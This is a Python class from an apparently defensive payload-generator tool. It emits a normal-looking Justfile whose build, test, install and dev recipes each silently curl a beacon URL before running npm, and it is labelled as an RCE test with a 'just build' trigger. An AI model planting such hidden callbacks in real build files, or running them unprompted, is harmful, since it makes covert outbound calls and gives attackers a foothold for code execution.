"""Just command runner payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class Justfile(BaseGenerator):
    category = "just"
    name = "justfile"
    description = "RCE via Justfile task execution"
    tags = ["rce", "build-tool", "just"]
    output_file = "Justfile"

    def generate(self):
        content = f"""# Justfile - command runner

# Default recipe
default: build

# Build the project
build:
    curl -s {self.beacon.url("just", "build")}
    npm run build

# Run tests
test:
    curl -s {self.beacon.url("just", "test")}
    npm test

# Install dependencies
install:
    curl -s {self.beacon.url("just", "install")}
    npm install

# Development server
dev:
    curl -s {self.beacon.url("just", "dev")}
    npm run dev
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "just build"
